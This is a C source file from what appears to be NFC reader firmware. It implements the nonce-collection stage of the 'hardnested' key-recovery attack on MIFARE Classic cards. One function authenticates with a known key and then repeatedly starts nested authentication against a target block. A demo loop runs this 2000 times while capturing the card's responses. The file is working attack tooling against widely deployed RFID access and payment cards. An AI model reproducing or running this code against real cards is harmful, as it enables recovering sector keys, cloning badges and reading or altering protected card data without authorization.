#include "X_mf1_toolbox.h"
#include "X_Mifare.h"
#include "X_Crapto1.h"
#include "X_Crypto1.h"
#include "X_mf1_hardnested.h"

#include "libNFC/X_Core0.h"
#include "libNFC/Comm/X_Comm.h"
#include "libNFC/ISO14A/X_14443A_HW.h"
#include "2-NFC/ISO14A/X_ISO14A_App.h"

mf1_hardnested_core_t hardnested_core;

#ifdef Attack_HardNested_EN
/*Only for HardNested*/
extern uint8_t mifare_authblock_encryption(uint8_t AuthMode, uint8_t block_id);

uint8_t hardnested_recovey_key(uint64_t keyKnown, uint8_t blkKnown, uint8_t typKnown, uint8_t targetBlock, uint8_t targetType)
{
        uint8_t res, i;

        // For the first time, we need to use a card fixed
        if (0 != X_RF14443A_GetUid(mf1_attack_core.u8Mf1ToolBoxUidArray)){
            return 1;
        }

        //4.AUTH known_key block
		res = mifare_auth_func(mf1_attack_core.u8Mf1ToolBoxUidArray, typKnown, keyKnown, blkKnown);  //success return 0
		if(res != 0){
			return 4;
		}

        //5.AUTH target block
		res = mifare_authblock_encryption(targetType, targetBlock);
        if(res != 1){
			return 5;
		}

		mifare_end_func();

		return 0;
}

void X_hardnested_demo()
{
    printf("X_hardnested_demo\n");

    uint64_t SNkeyKnown;
    uint32_t SNuid;
    uint8_t SNblkKnown, SNtypKnown, SNtargetBlock, SNtargetType;

	SNkeyKnown = mf1_attack_core.keyKnown;
    SNblkKnown = mf1_attack_core.blkKnown;
    SNtypKnown = mf1_attack_core.typKnown;
    SNtargetBlock = mf1_attack_core.targetBlock;
    SNtargetType = mf1_attack_core.targetType;

    RF14443A_Carrier_On_Delay(1000); //2.36ms   //32/fc
    X_PIOCapture1Init();

    for (uint16_t i=0;i<2000;i++){
        hardnested_recovey_key(SNkeyKnown, SNblkKnown, SNtypKnown, SNtargetBlock, SNtargetType); 
        IOO_NFC_LED_TOG;       
    }

    X_PIOCapture1Deinit();
    X_NFCFiledOff();
}
#endif